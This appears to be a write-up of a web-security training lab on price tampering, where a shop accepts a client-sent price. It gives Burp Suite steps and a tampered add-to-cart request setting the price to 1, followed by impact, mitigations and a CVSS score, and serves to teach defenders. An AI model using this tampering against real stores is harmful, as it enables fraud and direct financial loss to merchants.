# Title: Business Logic Flaw - Excessive Trust in Client-Side Controls (Price Tampering)

## Description
The application's purchasing workflow trusts price data supplied by the client. When an item is added to the basket, the product price is sent as a parameter in the request rather than being derived solely from server-side records. Because the server accepts and uses the client-provided price, an attacker can tamper with the value and purchase items for an arbitrary (e.g., drastically reduced) amount.

## Steps to Exploit
1. Log in and add the target item (e.g., the "Lightweight l33t leather jacket") to the basket.
2. Intercept the `POST /cart` add-to-basket request in Burp Suite.
3. Observe that the request includes a `price` parameter sourced from the client.
4. Modify the `price` value to a low amount (e.g., `1`).
5. Forward the request and proceed to checkout.
6. Complete the purchase at the tampered price.

## Proof of Concept

**Original add-to-cart request:**
```
POST /cart HTTP/1.1
Host: LAB-ID.web-security-academy.net
Content-Type: application/x-www-form-urlencoded

productId=1&redir=PRODUCT&quantity=1&price=133700
```

**Tampered request:**
```
POST /cart HTTP/1.1
Host: LAB-ID.web-security-academy.net
Content-Type: application/x-www-form-urlencoded

productId=1&redir=PRODUCT&quantity=1&price=1
```

The server stores the client-supplied price, so checkout charges only the tampered amount, allowing purchase of the jacket far below its real price.

![11101](images/11101.png)
![11102](images/11102.png)
![11103](images/11103.png)
![11104](images/11104.png)

## Impact
- Direct financial loss through under-charged or free purchases.
- Manipulation of order totals, discounts, and other client-trusted values.
- Erosion of transactional integrity across the commerce platform.
- Potential for large-scale abuse and fraud.

## Mitigation / Remediation
1. Never trust security- or finance-relevant values supplied by the client; derive prices server-side from authoritative records.
2. Recompute and validate the full order total on the server before payment.
3. Treat all client input as untrusted and validate against server-side state.
4. Add anomaly detection/alerting on orders with abnormal pricing.

## CVSS Score
**CVSS v3.1 Score: 7.5 (High)**
**Vector:** `CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:N/I:H/A:N`

### CVSS Justification
- **Attack Vector: Network** — Exploitable remotely via HTTP requests.
- **Attack Complexity: Low** — A single parameter edit.
- **Privileges Required: Low** — Requires a normal authenticated shopper account.
- **User Interaction: None** — Fully attacker-driven.
- **Scope: Unchanged** — Impact within the application.
- **Confidentiality Impact: None** — No data disclosure.
- **Integrity Impact: High** — Order/price integrity is fully subverted (financial loss).
- **Availability Impact: None** — No service disruption.
